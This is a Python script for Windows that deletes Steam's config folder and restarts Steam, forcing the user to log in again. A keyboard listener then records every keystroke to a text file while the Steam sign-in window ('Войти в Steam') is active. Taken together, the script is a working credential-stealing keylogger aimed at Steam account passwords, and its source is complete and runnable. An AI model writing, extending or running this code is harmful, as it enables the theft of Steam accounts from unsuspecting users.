import os
import shutil
import subprocess
import sys
import time
import psutil
from pynput import keyboard
import datetime
import pygetwindow as gw
import os
import psutil
import shutil
import winshell

def start_steam(path):
    try:
        subprocess.Popen(path, shell=True)
    except FileNotFoundError:
        print("File not found or path is incorrect")
        log("File not found or path is incorrect")
    except Exception as e:
        print(f"An error occurred: {e}")
        log(f"An error occurred: {e}")

def clean_log():
    with open("log.txt", 'w'):
        pass
def log(value):
    with open('log.txt', 'a') as file:
        file.write(str(value) + '\n')

def find_steam_by_desktop():
    def find_steam_shortcut_on_desktop():
        desktop = winshell.desktop()
        steam_shortcut = None

        # Look for the Steam shortcut on the desktop
        for shortcut in os.listdir(desktop):
            if shortcut.endswith('.lnk') and 'Steam' in shortcut:
                steam_shortcut = os.path.join(desktop, shortcut)
                break

        return steam_shortcut

    def search_steam_shortcut_in_folders():
        desktop = winshell.desktop()
        steam_shortcut = None

        # Check all folders on the desktop for the Steam shortcut
        for root, dirs, files in os.walk(desktop):
            for file in files:
                if file.endswith('.lnk') and 'Steam' in file:
                    steam_shortcut = os.path.join(root, file)
                    break
            if steam_shortcut:
                break

        return steam_shortcut

    def get_steam_executable_path(shortcut_path):
        if shortcut_path:
            shortcut = winshell.shortcut(shortcut_path)
            return shortcut.path

        return None

    # Look for the Steam shortcut on the desktop
    steam_shortcut_path = find_steam_shortcut_on_desktop()

    # If the Steam shortcut is not found on the desktop, search for it in all folders on the desktop
    if not steam_shortcut_path:
        steam_shortcut_path = search_steam_shortcut_in_folders()

    # Get the path to the Steam executable file
    steam_executable_path = get_steam_executable_path(steam_shortcut_path)

    if steam_executable_path:
        path = os.path.dirname(steam_executable_path)
        print(f"Path to the Steam executable file: {path}")
        log(f"Path to the Steam executable file: {path}")
        return path
    else:
        print("Steam shortcut not found on the desktop or in any folders on the desktop.")
        log("Steam shortcut not found on the desktop or in any folders on the desktop.")

def delete_steam_config():
    def delete_config(steam_exe_path):
        config_path = os.path.join(steam_exe_path, 'config')
        if os.path.exists(config_path) and os.path.isdir(config_path):
            try:
                shutil.rmtree(config_path)
                print("The 'config' folder and its contents have been deleted successfully.")
                log("The 'config' folder and its contents have been deleted successfully.")

                if steam_process:
                    steam_process.terminate()
                    print("Steam.exe process has been terminated.")
                    log("Steam.exe process has been terminated.")
                    start_steam(os.path.join(steam_exe_path, 'steam.exe'))
                    print("Steam.exe process has been started.")
                    log("Steam.exe process has been started.")
            except OSError as e:
                print(f"Error deleting 'config' folder: {e}")
                log(f"Error deleting 'config' folder: {e}")
        else:
            print("The 'config' folder does not exist. Exit from script.")
            log("The 'config' folder does not exist. Exit from script.")
            sys.exit()

    clean_log()

    steam_exe_path = None
    steam_process = None

    for proc in psutil.process_iter(['name', 'exe']):
        if proc.info['name'] == 'steam.exe':
            steam_exe_path = os.path.dirname(proc.info['exe'])
            steam_process = proc
            break

    if steam_exe_path is None:
        print("Steam not running. Search by desktop.")
        log("Steam not running. Search by desktop.")
        delete_config(find_steam_by_desktop())
    else:
        delete_config(steam_exe_path=steam_exe_path)
def is_steam_active():
    active_window = gw.getActiveWindow()
    if active_window is not None and active_window.title == 'Войти в Steam':
        return True
    return False

def on_press(key):
    try:
        if is_steam_active():
            with open("text.txt", "a") as file:
                file.write(f"{datetime.datetime.now()}: Key {key} pressed\n")
                print(f"Записана клавиша {key}")
    except Exception as e:
        print(f"Error: {str(e)}")
        log(f"Error: {str(e)}")

# Создаем слушатель клавиш
delete_steam_config()
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()